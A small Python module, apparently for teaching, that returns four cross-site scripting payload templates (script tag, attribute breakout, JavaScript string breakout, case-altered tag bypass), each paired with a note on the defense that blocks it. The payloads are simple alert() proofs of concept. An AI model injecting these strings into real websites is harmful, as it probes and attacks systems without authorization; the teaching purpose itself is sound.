"""
XSS Payload Module
Educational templates only (NON-EXECUTING)
Used to demonstrate contexts and filter bypass logic
"""


def generate_xss():
    payloads = [

        {
            "type": "Reflected XSS",
            "context": "HTML",
            "payload": "<script>alert('XSS')</script>",
            "note": "Basic script tag injection",
            "defense_note": "Blocked by output encoding or CSP"
        },

        {
            "type": "Attribute XSS",
            "context": "Attribute",
            "payload": "\" onmouseover=\"alert('XSS')",
            "note": "Breaks out of attribute context",
            "defense_note": "Blocked by proper attribute escaping"
        },

        {
            "type": "DOM-based XSS",
            "context": "JavaScript",
            "payload": "'); alert('XSS');//",
            "note": "Breaks JavaScript string execution",
            "defense_note": "Blocked by sanitizing DOM inputs"
        },

        {
            "type": "Encoded Bypass Example",
            "context": "HTML",
            "payload": "<ScRiPt>alert(1)</ScRiPt>",
            "note": "Case manipulation bypass attempt",
            "defense_note": "Blocked by case-insensitive filters"
        }

    ]

    return payloads
